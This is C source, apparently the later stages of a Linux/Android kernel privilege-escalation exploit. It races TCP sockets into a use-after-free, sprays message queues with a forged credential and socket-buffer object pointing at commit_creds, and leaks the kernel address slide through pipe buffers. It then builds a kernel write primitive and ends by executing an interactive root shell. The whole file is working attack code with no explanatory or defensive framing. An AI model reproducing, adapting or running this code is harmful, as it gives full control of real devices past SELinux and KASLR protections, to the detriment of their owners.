	if (pthread_create(&victim_id, NULL, cm_lane_main, &victim_lane))
		goto done;
	if (pthread_create(&q_id, NULL, cm_lane_main, &q_lane))
		goto done;
	for (spins = 0; spins < 100000; spins++) {
		if (atomic_load(&victim_lane.ready) &&
		    atomic_load(&q_lane.ready))
			break;
		cm_pause_us(50);
	}
	if (pthread_create(&old_id, NULL, cm_old_main, &old))
		goto done;
	for (spins = 0; spins < 100000; spins++) {
		if (atomic_load(&old.ready))
			break;
		cm_pause_us(50);
	}
	if (atomic_load(&old.error))
		goto done;
	atomic_store(&old.go, 1);
	for (spins = 0; spins < 100000; spins++) {
		if (atomic_load(&old.armed))
			break;
		cm_pause_us(50);
	}
	cm_pause_us(CM_RACE_DELAY_US);
	if (connect(g_victim_fd, &unspec, sizeof(unspec)))
		goto done;
	{
		uint64_t start = cm_now_ns() + CM_RACE_LEAD_NS;

		victim_lane.start_ns = start;
		q_lane.start_ns = start;
	}
	atomic_store(&victim_lane.go, 1);
	atomic_store(&q_lane.go, 1);
	for (spins = 0; spins < 200000; spins++) {
		if (atomic_load(&victim_lane.done) &&
		    atomic_load(&q_lane.done))
			break;
		cm_pause_us(50);
	}
	cm_pause_us(20000);
	ret = 0;
done:
	if (q_fd >= 0)
		close(q_fd);
	return ret;
}

static int cm_make_pair(struct cm_pair *pair)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(addr);
	int one = 1;
	int lfd;
	int cfd;
	int sfd;

	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		return -1;
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	if (bind(lfd, (struct sockaddr *)&addr, sizeof(addr)) ||
	    listen(lfd, 4) ||
	    getsockname(lfd, (struct sockaddr *)&addr, &length)) {
		close(lfd);
		return -1;
	}
	cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (cfd < 0) {
		close(lfd);
		return -1;
	}
	if (connect(cfd, (struct sockaddr *)&addr, sizeof(addr))) {
		close(cfd);
		close(lfd);
		return -1;
	}
	sfd = accept(lfd, NULL, NULL);
	if (sfd < 0) {
		close(cfd);
		close(lfd);
		return -1;
	}
	setsockopt(sfd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
	setsockopt(cfd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
	close(lfd);
	pair->tx = cfd;
	pair->rx = sfd;
	return 0;
}

static void cm_close_pair(struct cm_pair *pair)
{
	if (pair->tx >= 0) {
		close(pair->tx);
		pair->tx = -1;
	}
	if (pair->rx >= 0) {
		close(pair->rx);
		pair->rx = -1;
	}
}

static int cm_make_guards(struct cm_pair *guards, int want)
{
	int i;

	for (i = 0; i < want; i++) {
		guards[i].tx = -1;
		guards[i].rx = -1;
		if (cm_make_pair(&guards[i]))
			return i;
	}
	return i;
}

static void cm_arm_guard(struct cm_pair *pair)
{
	int sndbuf = 4096;

	if (pair->tx >= 0)
		setsockopt(pair->tx, SOL_SOCKET, SO_SNDBUF, &sndbuf,
			   sizeof(sndbuf));
	if (pair->rx >= 0)
		setsockopt(pair->rx, SOL_SOCKET, SO_RCVBUF, &sndbuf,
			   sizeof(sndbuf));
}

static void cm_drain_guard(struct cm_pair *pair)
{
	char buffer[4096];

	if (pair->tx >= 0)
		(void)send(pair->tx, buffer, sizeof(buffer),
			   MSG_DONTWAIT | MSG_NOSIGNAL);
	if (pair->rx >= 0)
		(void)recv(pair->rx, buffer, sizeof(buffer), MSG_DONTWAIT);
}


static void cm_put_u64(unsigned char *data, size_t off, uint64_t value)
{
	memcpy(data + off, &value, sizeof(value));
}
static void cm_put_u32(unsigned char *data, size_t off, uint32_t value)
{
	memcpy(data + off, &value, sizeof(value));
}
static void cm_build_fake(struct cm_message *message)
{
	const size_t fake = CM_FAKE_OBJECT_OFFSET;
	const uint64_t caps = CM_CAP_FULLSET;
	uint64_t security = CM_STOCK_SECURITY + g_slide;

	memset(message, 0, sizeof(*message));
	message->type = 1;
	cm_put_u64(message->text, fake + CM_OFF_CRED_USAGE, 3U);
	cm_put_u64(message->text, fake + CM_OFF_CRED_UID, 0);
	cm_put_u64(message->text, fake + CM_OFF_CRED_GID, 0);
	cm_put_u64(message->text, fake + CM_OFF_CRED_EUID, 0);
	cm_put_u64(message->text, fake + CM_OFF_CRED_EGID, 0);
	cm_put_u64(message->text, fake + CM_OFF_CRED_FSUID, 0);
	cm_put_u64(message->text, fake + CM_OFF_CRED_FSGID, 0);
	cm_put_u64(message->text, fake + CM_OFF_CRED_CAP_INH, caps);
	cm_put_u64(message->text, fake + CM_OFF_CRED_CAP_PRM, caps);
	cm_put_u64(message->text, fake + CM_OFF_CRED_CAP_EFF, caps);
	cm_put_u64(message->text, fake + CM_OFF_CRED_CAP_BSET, caps);
	cm_put_u64(message->text, fake + CM_OFF_CRED_SECURITY, security);
	cm_put_u64(message->text, fake + CM_OFF_CRED_USER,
		   CM_STOCK_ROOT_USER + g_slide);
	cm_put_u64(message->text, fake + CM_OFF_CRED_USER_NS,
		   CM_STOCK_INIT_USER_NS + g_slide);
	cm_put_u64(message->text, fake + CM_OFF_CRED_UCOUNTS,
		   CM_STOCK_INIT_UCOUNTS + g_slide);
	cm_put_u64(message->text, fake + CM_OFF_CRED_GROUP_INFO,
		   CM_STOCK_INIT_GROUPS + g_slide);
	cm_put_u64(message->text, fake + CM_OFF_SKB_DESTRUCTOR,
		   CM_STOCK_COMMIT_CREDS + g_slide);
	cm_put_u64(message->text, fake + CM_OFF_SKB_HEAD, 0);
	cm_put_u32(message->text, fake + CM_OFF_SKB_USERS, 1U);
	message->text[fake + CM_OFF_SKB_FCLONE] = CM_SKB_FCLONE_ORIG;
	cm_put_u32(message->text, fake + CM_OFF_SKB_FCLONE_REF, 1U);
}
static int cm_create_queues(void)
{
	int i;

	for (i = 0; i < CM_QUEUE_COUNT; i++) {
		g_queues[i] = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
		if (g_queues[i] < 0)
			return -1;
		g_queues_made++;
	}
	return 0;
}

static void cm_destroy_queues(void)
{
	unsigned int i;

	for (i = 0; i < g_queues_made; i++)
		(void)msgctl(g_queues[i], IPC_RMID, NULL);
	g_queues_made = 0;
}

static int cm_spray_cpu(int cpu)
{
	struct cm_message message;
	int first_queue = cpu * CM_QUEUES_PER_CPU;
	int sent = 0;
	int i;

	cm_build_fake(&message);
	for (i = 0; i < CM_MSGS_PER_CPU; i++) {
		int queue = first_queue + i / CM_MSGS_PER_QUEUE;

		if (queue >= CM_QUEUE_COUNT)
			break;
		if (msgsnd(g_queues[queue], &message, sizeof(message.text),
			   IPC_NOWAIT) && errno != EAGAIN)
			return -1;
		sent++;
	}
	return sent;
}

static int cm_purge_parent(void)
{
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };

	return connect(g_victim_fd, &unspec, sizeof(unspec));
}

static int cm_stage_two(const struct sock_filter *program,
			const struct cm_pair *guards, int guard_count)
{
	int cpu;
	int sent;
	int drained;
	int base;
	int i;
	int stage;

	for (stage = 0; stage < CM_FINAL_STAGES; stage++) {
		if (cm_tcp_race(program, (uint16_t)(stage * 64U)))
			continue;
		cm_destroy_queues();
		if (cm_create_queues())
			return -1;
		sent = 0;
		for (cpu = 0; cpu < CM_RECLAIM_CPUS; cpu++) {
			int part = cm_spray_cpu(cpu);

			if (part < 0)
				return -1;
			sent += part;
		}
		if (!sent)
			continue;
		for (i = 0; i < CM_FIRST_DRAIN && i < guard_count; i++)
			cm_drain_guard((struct cm_pair *)&guards[i]);
		drained = CM_FIRST_DRAIN;
		for (cpu = 0; cpu < CM_RECLAIM_CPUS; cpu++) {
			base = CM_FIRST_DRAIN +
			       cpu * CM_RECLAIM_GUARDS_PER_CPU;
			for (i = 0; i < CM_RECLAIM_GUARDS_PER_CPU; i++) {
				int index = base + i;

				if (index >= guard_count)
					break;
				cm_drain_guard((struct cm_pair *)&guards[index]);
				drained++;
			}
		}
		if (drained < CM_FIRST_DRAIN)
			continue;
		cm_pause_us(CM_SETTLE_US);
		(void)cm_purge_parent();
		cm_pause_us(CM_POST_PURGE_US);
		if (cm_cred_is_root() && cm_selinux_domain_is_kernel())
			return 0;
	}
	return -1;
}

struct cm_wmessage {
	long type;
	unsigned char text[CM_WMSG_TEXT];
};

static uint64_t cm_page_to_direct(uint64_t page)
{
	uint64_t pfn;

	if (!CM_VMEMMAP_BASE || !CM_VMEMMAP_RANGE || !CM_STRUCT_PAGE_BYTES)
		return 0;
	if (!CM_DIRECT_MAP_BASE)
		return 0;
	if (page < CM_VMEMMAP_BASE)
		return 0;
	if (page - CM_VMEMMAP_BASE >= CM_VMEMMAP_RANGE)
		return 0;
	pfn = (page - CM_VMEMMAP_BASE) / CM_STRUCT_PAGE_BYTES;
	return CM_DIRECT_MAP_BASE + (pfn << CM_PAGE_SHIFT);
}

static int cm_wprim_build(struct cm_wmessage *message, uint64_t self,
			  uint64_t target, uint32_t truesize)
{
	const size_t fake = CM_FAKE_OBJECT_OFFSET;
	uint64_t text = self + CM_MSG_MSG_HEADER;
	uint64_t sk = target - (uint64_t)CM_OFF_SOCK_RMEM_ALLOC;
	size_t sk_off;

	if (!self || !target)
		return -1;
	if (sk < text)
		return -1;
	sk_off = (size_t)(sk - text);
	if (sk_off >= CM_WMSG_TEXT)
		return -1;
	if (sk_off + CM_OFF_SOCK_PROT + 8 > CM_WMSG_TEXT)
		return -1;
	if (sk_off + CM_OFF_SOCK_FORWARD_ALLOC + 4 > CM_WMSG_TEXT)
		return -1;
	if (sk_off + CM_OFF_PROTO_MEMORY_ALLOCATED + 4 > CM_WMSG_TEXT)
		return -1;
	if (fake + CM_OFF_SKB_TRUESIZE + 4 > CM_WMSG_TEXT)
		return -1;
	if (fake + CM_OFF_SKB_FCLONE >= CM_WMSG_TEXT)
		return -1;
	if (fake + CM_OFF_SKB_FCLONE_REF + 4 > CM_WMSG_TEXT)
		return -1;
	memset(message, 0, sizeof(*message));
	message->type = 1;
	cm_put_u64(message->text, fake + CM_OFF_SKB_SK, sk);
	cm_put_u64(message->text, fake + CM_OFF_SKB_DESTRUCTOR,
		   CM_STOCK_SOCK_RFREE + g_slide);
	cm_put_u64(message->text, fake + CM_OFF_SKB_HEAD, 0);
	cm_put_u32(message->text, fake + CM_OFF_SKB_TRUESIZE, truesize);
	message->text[fake + CM_OFF_SKB_FCLONE] = CM_SKB_FCLONE_ORIG;
	cm_put_u32(message->text, fake + CM_OFF_SKB_FCLONE_REF, 1);
	cm_put_u64(message->text, sk_off + CM_OFF_SOCK_PROT, sk);
	cm_put_u32(message->text, sk_off + CM_OFF_SOCK_FORWARD_ALLOC, 0);
	cm_put_u32(message->text, sk_off + CM_OFF_PROTO_MEMORY_ALLOCATED, 0);
	return 0;
}

static int cm_spray_wprim_cpu(int cpu, uint64_t self, uint64_t target,
			      uint32_t truesize)
{
	struct cm_wmessage message;
	int first_queue = cpu * CM_QUEUES_PER_CPU;
	int sent = 0;
	int i;

	if (cm_wprim_build(&message, self, target, truesize))
		return -1;
	for (i = 0; i < CM_MSGS_PER_CPU; i++) {
		int queue = first_queue + i / CM_MSGS_PER_QUEUE;

		if (queue >= CM_QUEUE_COUNT)
			break;
		if (msgsnd(g_queues[queue], &message, sizeof(message.text),
			   IPC_NOWAIT) && errno != EAGAIN)
			return -1;
		sent++;
	}
	return sent;
}

static int cm_wprim_round(const struct sock_filter *program, uint16_t port,
			  const struct cm_pair *guards, int guard_count,
			  uint64_t self, uint64_t target, uint32_t truesize)
{
	int cpu;
	int sent;
	int drained;
	int base;
	int i;

	if (cm_tcp_race(program, port))
		return -1;
	cm_destroy_queues();
	if (cm_create_queues())
		return -1;
	sent = 0;
	for (cpu = 0; cpu < CM_RECLAIM_CPUS; cpu++) {
		int part = cm_spray_wprim_cpu(cpu, self, target, truesize);

		if (part < 0)
			return -1;
		sent += part;
	}
	if (!sent)
		return -1;
	for (i = 0; i < CM_FIRST_DRAIN && i < guard_count; i++)
		cm_drain_guard((struct cm_pair *)&guards[i]);
	drained = CM_FIRST_DRAIN;
	for (cpu = 0; cpu < CM_RECLAIM_CPUS; cpu++) {
		base = CM_FIRST_DRAIN + cpu * CM_RECLAIM_GUARDS_PER_CPU;
		for (i = 0; i < CM_RECLAIM_GUARDS_PER_CPU; i++) {
			int index = base + i;

			if (index >= guard_count)
				break;
			cm_drain_guard((struct cm_pair *)&guards[index]);
			drained++;
		}
	}
	if (drained < CM_FIRST_DRAIN)
		return -1;
	cm_pause_us(CM_SETTLE_US);
	(void)cm_purge_parent();
	cm_pause_us(CM_POST_PURGE_US);
	return 0;
}

static int cm_create_pipes(int (*pipes)[2], unsigned int want,
			   unsigned int *made)
{
	struct rlimit limit;
	unsigned int i;

	*made = 0;
	if (getrlimit(RLIMIT_NOFILE, &limit))
		return -1;
	if (want > (unsigned int)limit.rlim_cur / 4U)
		want = (unsigned int)limit.rlim_cur / 4U;
	if (want > CM_MAX_PIPES)
		want = CM_MAX_PIPES;
	for (i = 0; i < want; i++) {
		pipes[i][0] = -1;
		pipes[i][1] = -1;
		if (pipe2(pipes[i], O_CLOEXEC | O_NONBLOCK))
			break;
		(*made)++;
	}
	return *made ? 0 : -1;
}

static void cm_resize_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned int i;

	for (i = 0; i < made; i++)
		(void)fcntl(pipes[i][1], F_SETPIPE_SZ, CM_LEAK_PIPE_SIZE);
}

static void cm_fill_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned char buffer[4096];
	unsigned int i;

	memset(buffer, 0x50, sizeof(buffer));
	for (i = 0; i < made; i++) {
		size_t written = 0;

		while (written < CM_PIPE_FILL) {
			ssize_t n = write(pipes[i][1], buffer, sizeof(buffer));

			if (n <= 0)
				break;
			written += (size_t)n;
		}
	}
}

static void cm_retire_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned int i;

	for (i = 0; i < made; i++) {
		if (pipes[i][0] >= 0) {
			(void)fcntl(pipes[i][0], F_SETPIPE_SZ, 16384);
			close(pipes[i][0]);
			pipes[i][0] = -1;
		}
		if (pipes[i][1] >= 0) {
			close(pipes[i][1]);
			pipes[i][1] = -1;
		}
	}
}

static uint64_t cm_leak_pipe_page(void)
{
	int pipes[CM_MAX_PIPES][2];
	unsigned int made = 0;
	unsigned char peek[CM_LEAK_PEEK_MAX];
	uint64_t page = 0;
	unsigned int i;
	ssize_t got;

	memset(pipes, -1, sizeof(pipes));
	if (cm_create_pipes(pipes, CM_LEAK_PIPES, &made))
		return 0;
	cm_resize_pipes(pipes, made);
	cm_fill_pipes(pipes, made);
	cm_pause_us(CM_LEAK_SETTLE_US);
	got = recv(g_victim_fd, peek, sizeof(peek), MSG_PEEK | MSG_DONTWAIT);
	if (got > 0) {
		for (i = 0; i + 8 <= (unsigned int)got; i += 8) {
			uint64_t value;

			memcpy(&value, peek + i, sizeof(value));
			if (CM_STOCK_ANON_PIPE_BUF_OPS && !g_text_base &&
			    value >= CM_STOCK_ANON_PIPE_BUF_OPS &&
			    value - CM_STOCK_ANON_PIPE_BUF_OPS <
				    CM_KASLR_MAX_SLIDE &&
			    !((value - CM_STOCK_ANON_PIPE_BUF_OPS) &
			      (CM_KASLR_ALIGN - 1U))) {
				g_slide = value - CM_STOCK_ANON_PIPE_BUF_OPS;
				g_text_base = CM_TEXT_BASE + g_slide;
			}
			if (!page && CM_VMEMMAP_BASE && CM_VMEMMAP_RANGE &&
			    value >= CM_VMEMMAP_BASE &&
			    value - CM_VMEMMAP_BASE < CM_VMEMMAP_RANGE)
				page = value;
			if (page && g_text_base)
				break;
		}
	}
	cm_retire_pipes(pipes, made);
	return page;
}

static int cm_leak_slide_stage(const struct sock_filter *program)
{
	int attempt;

	if (g_text_base)
		return 0;
	for (attempt = 0; attempt < CM_LEAK_STAGE_ATTEMPTS; attempt++) {
		if (cm_tcp_race(program,
				(uint16_t)(CM_LEAK_PORT_OFFSET +
					   (unsigned int)attempt * 64U)))
			continue;
		(void)cm_leak_pipe_page();
		if (g_text_base)
			return 0;
	}
	return -1;
}

static int cm_wprim_probe(void)
{
	unsigned char buffer[sizeof(long) + CM_WMSG_TEXT + 1024];
	unsigned int i;

	for (i = 0; i < g_queues_made; i++) {
		for (;;) {
			ssize_t got;

			got = msgrcv(g_queues[i], buffer,
				     sizeof(buffer) - sizeof(long), 0,
				     IPC_NOWAIT | MSG_NOERROR);
			if (got < 0)
				break;
			if (got > (ssize_t)CM_WMSG_TEXT)
				return 0;
		}
	}
	return -1;
}

static int cm_wprim_stage(const struct sock_filter *program,
			  const struct cm_pair *guards, int guard_count)
{
	uint64_t page;
	uint64_t page_direct;
	uint32_t delta;
	uint32_t truesize;
	unsigned int slot;
	int attempt;

	delta = (uint32_t)(CM_WPRIM_GOAL_TS - CM_WMSG_TEXT);
	truesize = (uint32_t)(0U - delta);
	for (attempt = 0; attempt < CM_WPRIM_ATTEMPTS; attempt++) {
		int done = 0;

		page = cm_leak_pipe_page();
		if (!page)
			continue;
		page_direct = cm_page_to_direct(page);
		if (!page_direct)
			continue;
		if (page_direct & (CM_WMSG_SLOT - 1))
			continue;
		for (slot = 0; slot + 1 < CM_WMSG_SLOTS; slot++) {
			uint64_t self = page_direct +
					(uint64_t)slot * CM_WMSG_SLOT;
			uint64_t target = page_direct +
					  (uint64_t)(slot + 1) * CM_WMSG_SLOT +
					  CM_OFF_MSG_TS;

			if (cm_wprim_round(program,
					   (uint16_t)(0x200U + slot * 64U),
					   guards, guard_count, self, target,
					   truesize) == 0)
				done++;
		}
		if (!done)
			continue;
		if (cm_wprim_probe() == 0)
			return 0;
	}
	return -1;
}

static void cm_become_root_shell(void)
{
	char *args[] = { (char *)"sh", (char *)"-i", NULL };
	char *env[] = { (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
			(char *)"HOME=/", NULL };

	(void)setresgid(0, 0, 0);
	(void)setresuid(0, 0, 0);
	execve(CM_SHELL_PATH, args, env);
	execve("/system/bin/sh", args, env);
	_exit(127);
}

static int cm_stage_two_prepare(void)
{
	struct sock_filter *program;
	struct cm_pair *guards;
	int guard_count;
	int ret;
	int i;

	program = calloc(CM_FILTER_INSNS, sizeof(*program));
	if (!program)
		return -1;
	if (cm_build_filter(program)) {
		free(program);
		return -1;
	}
	if (!g_text_base && cm_leak_slide_stage(program)) {
		free(program);
		return -1;
	}
	guards = calloc(CM_GUARD_COUNT, sizeof(*guards));
	if (!guards) {
		free(program);
		return -1;
	}
	guard_count = cm_make_guards(guards, CM_GUARD_COUNT);
	if (guard_count < CM_FIRST_DRAIN) {
		free(guards);
		free(program);
		return -1;
	}
	for (i = 0; i < guard_count; i++)
		cm_arm_guard(&guards[i]);
	ret = cm_stage_two(program, guards, guard_count);
	if (ret != 0)
		ret = cm_wprim_stage(program, guards, guard_count);
	for (i = 0; i < guard_count; i++)
		cm_close_pair(&guards[i]);
	free(guards);
	free(program);
	return ret;
}

static int cm_targets_configured(void)
{
	if (!CM_STOCK_NFULNL_LOGGER || !CM_NFULNL_LOGGER_IMAGE_OFF)
		return 0;
	if (!CM_STOCK_COMMIT_CREDS || !CM_STOCK_ROOT_USER)
		return 0;
	if (!CM_STOCK_INIT_USER_NS || !CM_STOCK_INIT_UCOUNTS)
		return 0;
	if (!CM_STOCK_INIT_GROUPS || !CM_STOCK_SECURITY)
		return 0;
	if (!CM_FAKE_OBJECT_OFFSET || !CM_OFF_SKB_DESTRUCTOR)
		return 0;
	if (!CM_OFF_CRED_SECURITY || !CM_MSG_MSG_TYPE_OFFSET)
		return 0;
	if (!CM_OFF_SELINUX_SID)
		return 0;
	if (!CM_STOCK_SOCK_RFREE || !CM_OFF_SOCK_RMEM_ALLOC)
		return 0;
	if (!CM_OFF_SOCK_PROT || !CM_OFF_MSG_TS)
		return 0;
	if (!CM_VMEMMAP_BASE || !CM_VMEMMAP_RANGE)
		return 0;
	if (!CM_STRUCT_PAGE_BYTES || !CM_DIRECT_MAP_BASE)
		return 0;
	if (!CM_OFF_SKB_FCLONE || !CM_OFF_SKB_FCLONE_REF)
		return 0;
	if (!CM_OFF_SKB_USERS || !CM_OFF_SKB_HEAD)
		return 0;
	if (!CM_SKB_FCLONE_ORIG)
		return 0;
	if (!CM_OFF_PROTO_MEMORY_ALLOCATED || !CM_OFF_SOCK_FORWARD_ALLOC)
		return 0;
	return 1;
}

int main(int argc, char **argv)
{
	int attempt;
	int rc;

	setvbuf(stdout, NULL, _IONBF, 0);
	(void)cm_helper_mode(argc, argv);
	if (getenv("UAR_COMBO_REEXEC") && geteuid() != 0)
		return 1;
	if (getuid() == 0 || geteuid() == 0)
		cm_become_root_shell();
	if (!cm_targets_configured())
		return 10;
	if (readlink("/proc/self/exe", g_self_path,
		     sizeof(g_self_path) - 1) <= 0)
		return 1;
	if (snprintf(g_helper_path, sizeof(g_helper_path), "%s.%d",
		     CM_ROOT_HELPER_PATH, (int)getpid()) >=
	    (int)sizeof(g_helper_path))
		return 1;
	{
		int fds[2];

		if (pipe(fds))
			return 1;
		g_control_read = fds[0];
		g_control_write = fds[1];
	}
	cm_pin(0);

	atomic_init(&g_shared.victims_pinned, 0);
	atomic_init(&g_shared.credential_phase, 0);
	atomic_init(&g_shared.allocations_completed, 0);
	atomic_init(&g_shared.probe_gate, 0);
	atomic_init(&g_shared.winner_pid, 0);
	atomic_init(&g_shared.stage_one_done, 0);
	atomic_init(&g_shared.stop, 0);

	(void)cm_leak_kaslr();
	rc = -1;
	for (attempt = 0; attempt < CM_MAX_ATTEMPTS; attempt++) {
		rc = cm_stage_one(&cm_profiles[attempt]);
		if (rc == 0)
			break;
	}
	if (!atomic_load(&g_shared.winner_pid)) {
		cm_destroy_queues();
		return 2;
	}
	(void)cm_wait_helper();
	atomic_store(&g_shared.stop, 0);
	rc = cm_stage_two_prepare();
	cm_destroy_queues();
	if (rc == 0 && cm_cred_is_root())
		cm_become_root_shell();
	return 3;
}